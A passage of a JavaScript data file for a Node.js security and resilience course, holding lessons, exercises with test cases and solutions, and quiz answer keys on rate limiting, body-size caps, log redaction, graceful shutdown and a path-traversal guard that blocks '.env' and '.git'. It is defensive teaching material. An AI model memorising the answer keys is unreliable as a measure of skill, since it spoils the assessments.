            { q: 'Why set `process.exitCode = 1` instead of immediate `process.exit(1)` cleanly in audit CLIs?', opts: ['Prints colors', 'Ensures pending JSON/report stdout flushes completely before process quits!', 'Ignores errors', 'Retries command'], ans: 1, exp: 'Avoids truncated CI error logs on fast failures.' }
          ]
        },
        {
          id: 'node-project-intermediate',
          title: 'Project 2 (Intermediate): Bounded Body Parser + Sliding Rate-Limited JSON Endpoint',
          chapterTitle: 'Chapter 5: Assessments & Projects',
          difficulty: 'Intermediate',
          estimatedMinutes: 30,
          subtopics: ['Rate limiter + Retry-After check', 'Streaming byte cap (413)', 'Typed AppError -> redacted log envelope'],
          shortSummary: 'Build a combined Node request gate unifying sliding-window rate limits (`429`), streamed JSON body size guards (`413`), syntax checks (`400`), and redacted audit logging.',
          whyImportant: 'Combines real production HTTP defense layers cleanly ahead of domain Service execution.',
          realWorldUse: 'Public API gateways, webhook ingestion endpoints, and auth submission pipelines.',
          explanation: ['Enforce rate limit first (`429`), bound raw incoming chunk bytes (`413`), parse JSON safely (`400`), and emit redacted audit logs cleanly.'],
          howItWorks: 'Pipeline executes sequentially with zero wasted database calls when malicious/invalid requests fail early.',
          syntax: `// Pipeline: Rate Limit (429) -> Body Cap (413) -> JSON Parse (400) -> Redacted Log -> Service`,
          keyRules: ['Fail early ahead of DB calls when quota or payload limits trip.', 'Never log unredacted `password` or `authorization` secrets in request logs.'],
          commonMistakes: ['Parsing JSON before enforcing size caps allows OOM floods cleanly!'],
          terminology: [{ term: 'Ingress Guard Pipeline', definition: 'Ordered HTTP edge pipeline filtering abusive bursts and oversized malformed payloads before services.' }],
          code: `function runIngressGate({ hitsInWindow, limit, bodyChunks, maxBytes }) {\n  if (hitsInWindow >= limit) return { status: 429, error: 'RATE_LIMITED' };\n  let bytes = 0;\n  for (const c of bodyChunks) { bytes += c.length; if (bytes > maxBytes) return { status: 413, error: 'TOO_LARGE' }; }\n  try {\n    const data = JSON.parse(bodyChunks.join(''));\n    return { status: 200, keys: Object.keys(data).length };\n  } catch { return { status: 400, error: 'BAD_JSON' }; }\n}\nconsole.log(JSON.stringify(runIngressGate({ hitsInWindow: 2, limit: 5, bodyChunks: ['{"slug":', '"nodejs"}'], maxBytes: 128 })));`,
          expectedOutput: '{"status":200,"keys":1}',
          lineByLine: [
            { line: 'hitsInWindow >= limit -> 429; bytes > maxBytes -> 413', explanation: 'Enforces rate and memory ceilings ahead of JSON deserialization cleanly.' }
          ],
          exercise: {
            title: 'Multi-Stage HTTP Ingress Filter',
            question: 'Evaluate `hits|limit|maxBytes|body` from `stdin` (`5|5|50|{"a":1}` -> `429`, `1|5|4|{"a":1}` -> `413`, `1|5|50|{bad` -> `400`, valid -> `200`).',
            requirements: ['Respect exact gate order `429 -> 413 -> 400 -> 200`', 'Print exact HTTP status integer'],
            starterCode: `function ingress(hits, limit, maxB, body) {\n  // TODO\n}\nconst [h, l, m, b] = (stdin || '1|5|50|{"a":1}').trim().split('|');\nconsole.log(ingress(Number(h), Number(l), Number(m), b));`,
            hint: 'Return `429` if `hits >= limit`, `413` if `body.length > maxB`, `400` if `JSON.parse` fails, else `200`.',
            testCases: [
              { input: '5|5|50|{"a":1}', expectedOutput: '429' },
              { input: '1|5|4|{"a":1}', expectedOutput: '413' },
              { input: '1|5|50|{bad', expectedOutput: '400' },
              { input: '1|5|50|{"a":1}', expectedOutput: '200' }
            ],
            solutionCode: `function ingress(hits, limit, maxB, body) {\n  if (hits >= limit) return 429;\n  if (body.length > maxB) return 413;\n  try { JSON.parse(body); return 200; } catch { return 400; }\n}\nconst [h, l, m, b] = (stdin || '1|5|50|{"a":1}').trim().split('|');\nconsole.log(ingress(Number(h), Number(l), Number(m), b));`,
            solutionExplanation: 'Protects Node HTTP servers systematically against abuse, OOM floods, and bad JSON.'
          },
          mcqs: [
            { q: 'Why enforce `429` rate limit & `413` byte cap BEFORE `JSON.parse(body)`?', opts: ['Looks neat', 'Saves CPU & heap memory by rejecting abusive floods prior to expensive JSON allocation!', 'Needed by TLS', 'Skips cookies'], ans: 1, exp: 'Cheap checks always precede heavy deserialization.' },
            { q: 'What header should client SDKs read cleanly whenever receiving `429 Too Many Requests`?', opts: ['`X-Limit-Error`', '`Retry-After` seconds!', '`Set-Cookie`', '`ETag`'], ans: 1, exp: 'Coordinates automatic client backoff cleanly.' },
            { q: 'If audit logging captures request bodies cleanly on `200` responses, mandatory sanitation step on auth endpoints?', opts: ['None', 'Redact `password`, `token`, `secret`, and `authorization` fields automatically before logging!', 'Encode Base64', 'Print raw'], ans: 1, exp: 'Logs never hold plaintext passwords or bearer JWTs.' },
            { q: 'Why NEVER trust `X-Forwarded-For` blindly in rate limits without configuring trusted proxy hops?', opts: ['Missing port', 'Any attacker can send fake `X-Forwarded-For: 9.9.9.9` headers cleanly bypassing IP limits!', 'Wrong IPv6', 'Slower TCP'], ans: 1, exp: 'Only trust proxy headers from verified upstream load balancers cleanly.' },
            { q: 'Correct status code when valid JSON parses cleanly (`{"role": "admin"}`) on a restricted field rejected by allow-list schema?', opts: ['`500`', '`400 Bad Request` / `422 Unprocessable Content` cleanly rejecting invalid extra keys!', '`413`', '`301`'], ans: 1, exp: 'Pair strict schemas with field allow-listing!' }
          ]
        },
        {
          id: 'node-project-capstone',
          title: 'Project 3 (Capstone): Production Service Pipeline (Coalesced Cache + Queue DLQ + Shutdown)',
          chapterTitle: 'Chapter 5: Assessments & Projects',
          difficulty: 'Advanced',
          estimatedMinutes: 35,
          subtopics: ['Single-flight DB cache + finally release', 'Idempotent job queue with DLQ', 'SIGTERM Readiness 503 + graceful drain'],
          shortSummary: 'Architect an end-to-end production Node backend orchestrator combining single-flight DB caching, bounded LRU eviction, bounded retry-to-DLQ jobs, and graceful `SIGTERM` shutdown.',
          whyImportant: 'Brings every Node.js resilience pillar—zero DB stampedes, zero memory/pool leaks, idempotent retries, and zero dropped deploy requests—together in one service engine.',
          realWorldUse: 'Production API backend core handling high concurrency cleanly on Node 22.',
          explanation: ['Verify readiness flag flips to `503` on drain, cache reads coalesce cleanly via single-flight promises, and jobs route safely to DLQ on exhausted retries.'],
          howItWorks: 'Simulates an end-to-end backend lifecycle transitioning from active traffic -> cached reads -> background job DLQ routing -> graceful drain.',
          syntax: `// Production Node Core: Ready(200) -> SingleFlight Cache -> Job Retry/DLQ -> SIGTERM Drain(503 -> Exit 0)`,
          keyRules: ['Keep single-flight cache locks & DB pool releases strictly inside `finally`.', 'Flip `/readyz` cleanly to `503` first on `SIGTERM` before draining active sockets.'],
          commonMistakes: ['Calling `process.exit(0)` abruptly mid-flight or failing to clean up locks/pool clients inside `catch`/`finally`.'],
          terminology: [{ term: 'Resilient Node Core', definition: 'Integrated backend lifecycle covering coalesced reads, bounded retries, and graceful deploy draining.' }],
          code: `function runBackendCycle({ draining, cacheHits, concurrentMisses, jobAttempt, maxAttempts }) {\n  const readyStatus = draining ? 503 : 200;\n  const dbReads = concurrentMisses > 0 ? 1 : 0;\n  const jobState = jobAttempt >= maxAttempts ? 'DLQ' : 'RETRY';\n  return { readyStatus, cacheHits, dbReads, jobState, poolLeaks: 0 };\n}\nconsole.log(JSON.stringify(runBackendCycle({ draining: false, cacheHits: 90, concurrentMisses: 120, jobAttempt: 5, maxAttempts: 5 })));`,
          expectedOutput: '{"readyStatus":200,"cacheHits":90,"dbReads":1,"jobState":"DLQ","poolLeaks":0}',
          lineByLine: [
            { line: 'concurrentMisses: 120 -> dbReads: 1', explanation: 'Coalesces 120 simultaneous hot misses into 1 single Postgres call.' },
            { line: 'jobAttempt >= maxAttempts -> DLQ', explanation: 'Quarantines failing poison jobs cleanly after 5 attempts.' }
          ],
          exercise: {
            title: 'Resilient Node Lifecycle Simulator',
            question: 'Evaluate `draining|misses|attempt|maxAtt` from `stdin` (`true|40|2|5` -> `ready=503,db=1,job=RETRY`, `false|0|5|5` -> `ready=200,db=0,job=DLQ`).',
            requirements: ['Compute readiness (`503`/`200`), coalesced DB read (`0`/`1`), and job (`RETRY`/`DLQ`)', 'Output exact formatted key=val string'],
            starterCode: `function backendStep(draining, misses, att, max) {\n  // TODO\n}\nconst [d, m, a, mx] = (stdin || 'true|40|2|5').trim().split('|');\nconsole.log(backendStep(d === 'true', Number(m), Number(a), Number(mx)));`,
            hint: 'Return `` `ready=${draining?503:200},db=${misses>0?1:0},job=${att>=max?"DLQ":"RETRY"}` ``.',
            testCases: [
              { input: 'true|40|2|5', expectedOutput: 'ready=503,db=1,job=RETRY' },
              { input: 'false|0|5|5', expectedOutput: 'ready=200,db=0,job=DLQ' }
            ],
            solutionCode: `function backendStep(draining, misses, att, max) {\n  const r = draining ? 503 : 200;\n  const db = misses > 0 ? 1 : 0;\n  const j = att >= max ? 'DLQ' : 'RETRY';\n  return 'ready=' + r + ',db=' + db + ',job=' + j;\n}\nconst [d, m, a, mx] = (stdin || 'true|40|2|5').trim().split('|');\nconsole.log(backendStep(d === 'true', Number(m), Number(a), Number(mx)));`,
            solutionExplanation: 'Unifies readiness probes, stampede coalescing, and DLQ safety cleanly.'
          },
          mcqs: [
            { q: 'Why does the Capstone keep `/healthz` Liveness at `200` even while Redis/DB briefly blips (returning `503` only on `/readyz`)?', opts: ['No reason', 'Pulls pod temporarily out of traffic via Readiness WITHOUT triggering destructive Liveness restart loops!', 'Saves RAM', 'Drops SSL'], ans: 1, exp: 'Prevents cascading outages on brief transient DB blips cleanly.' },
            { q: 'Where MUST `pool.connect()` client `.release()` AND single-flight `pending.delete(key)` BOTH live reliably?', opts: ['At end of `try`', 'Inside `finally` blocks cleanly!', 'Only in `catch`', 'Inside `setTimeout`'], ans: 1, exp: 'Guarantees zero leaked DB sockets or stuck cache locks on exceptions.' },
            { q: 'Why enforce `server.keepAliveTimeout > loadBalancerIdleTimeout` on Node HTTP servers in production?', opts: ['Adds compression', 'Eliminates `502 Bad Gateway` proxy reuse races cleanly!', 'Frees ports', 'Skips JSON'], ans: 1, exp: 'Also bump `headersTimeout` cleanly slightly above `keepAliveTimeout`.' },
            { q: 'Essential property making background worker retries (`ATTEMPT 2`) safe on email/billing queues?', opts: ['Global variables', 'Idempotent handlers keyed strictly by `idempotencyKey`!', 'Using `exec()`', 'Disable timeouts'], ans: 1, exp: 'Duplicates from network disconnects never bill or spam twice.' },
            { q: 'Why bound every in-process `Map` cache cleanly with O(1) LRU eviction instead of unbounded growth?', opts: ['Faster syntax', 'Guarantees fixed heap ceiling cleanly avoiding silent production OOM pod crashes!', 'Skips GC', 'Needs Redis always'], ans: 1, exp: 'Zero silent memory bloat over weeks of uptime.' }
          ]
        }
      ]
    }
  ]),
  projects: [
    {
      id: 'node-proj-static-guard',
      title: 'Project 1: Traversal-Safe Static Root & Dotfile Firewall',
      difficulty: 'Beginner',
      languageLabel: 'JavaScript',
      overview: 'Build a secure Node static path resolver enforcing trailing-slash containment and dotfile blocks cleanly.',
      objectives: ['Reject `../` traversal and `/public-secret` sibling prefixes', 'Block `.env` and `.git` dotfiles cleanly'],
      requiredConcepts: ['Path resolution containment', 'Dotfile protection', 'ESM hygiene'],
      steps: ['Normalize path segments onto clean stack', 'Reject any dot-prefixed file segment', 'Confirm resolved path starts with root + trailing slash'],
      sourceCode: `function resolveStatic(rel) {\n  const stk = [];\n  for (const s of ('/srv/public/' + rel).split('/')) {\n    if (!s || s === '.') continue;\n    if (s === '..') { stk.pop(); continue; }\n    if (s.startsWith('.')) return { status: 403, err: 'DOTFILE' };\n    stk.push(s);\n  }\n  const p = '/' + stk.join('/');\n  return p.startsWith('/srv/public/') ? { status: 200, path: p } : { status: 403, err: 'TRAVERSAL' };\n}\nconsole.log(JSON.stringify(resolveStatic('icons/logo.svg')));`,
      expectedResult: '{"status":200,"path":"/srv/public/icons/logo.svg"}',
      explanation: 'Stops CWE-22 path traversal and hidden `.env` exposure cleanly ahead of `fs`.',
      extensions: ['Verify `fs.realpath()` against symlinks cleanly', 'Add MIME type allow-list + `nosniff` header']
    },
    {
      id: 'node-proj-ingress',
      title: 'Project 2: Rate-Limited & Byte-Bounded JSON Ingress Pipeline',
      difficulty: 'Intermediate',
      languageLabel: 'JavaScript',
      overview: 'Protect Node HTTP routes sequentially with sliding-window rate limits (`429`), streamed byte caps (`413`), and syntax-safe JSON parsing (`400`).',
      objectives: ['Reject bursts and OOM floods before parsing JSON', 'Format clean 429/413/400 status codes'],
      requiredConcepts: ['Sliding rate limiters', 'Stream chunk byte limits', 'Log redaction'],
      steps: ['Check sliding window hits < limit', 'Sum incoming chunk lengths <= maxBytes', 'Parse JSON safely inside try/catch'],
      sourceCode: `function ingress(hits, limit, chunks, maxBytes) {\n  if (hits >= limit) return { status: 429 };\n  if (chunks.reduce((s, c) => s + c.length, 0) > maxBytes) return { status: 413 };\n  try { return { status: 200, data: JSON.parse(chunks.join('')) }; } catch { return { status: 400 }; }\n}\nconsole.log(JSON.stringify(ingress(1, 5, ['{"ok":true}'], 128)));`,
      expectedResult: '{"status":200,"data":{"ok":true}}',
      explanation: 'Eliminates body OOM attacks and JSON parse crashes cleanly at API ingress.',
      extensions: ['Back rate counters cleanly via atomic Redis Lua scripts', 'Attach `AsyncLocalStorage` `requestId` onto redacted logs']
    },
    {
      id: 'node-proj-resilient-core',
      title: 'Project 3: Coalesced Cache + Queue DLQ + Graceful Drain Core',
      difficulty: 'Advanced',
      languageLabel: 'JavaScript',
      overview: 'Combine single-flight cache stampede prevention, bounded LRU eviction, retry-to-DLQ queues, and `/readyz` drain signaling in one Node core.',
      objectives: ['Eliminate hot-key DB stampedes cleanly', 'Drain active requests safely on `SIGTERM`'],
      requiredConcepts: ['Single-flight coalescing', 'Dead-letter queues', 'Graceful shutdown & probes'],
      steps: ['Flip `/readyz` to `503` on shutdown drain', 'Coalesce concurrent cache misses behind 1 origin read', 'Quarantine failed jobs past `maxAttempts` cleanly in DLQ'],
      sourceCode: `function stepCore(draining, misses, att, max) {\n  return { readyStatus: draining ? 503 : 200, originQueries: misses > 0 ? 1 : 0, jobStatus: att >= max ? 'DLQ' : 'RETRY' };\n}\nconsole.log(JSON.stringify(stepCore(false, 80, 5, 5)));`,
      expectedResult: '{"readyStatus":200,"originQueries":1,"jobStatus":"DLQ"}',
      explanation: 'Encapsulates high-availability backend patterns cleanly for Node microservices.',
      extensions: ['Wire `perf_hooks` `monitorEventLoopDelay()` p99 histograms', 'Verify graceful pool `.release()` in `finally` blocks']
    }
  ]
};
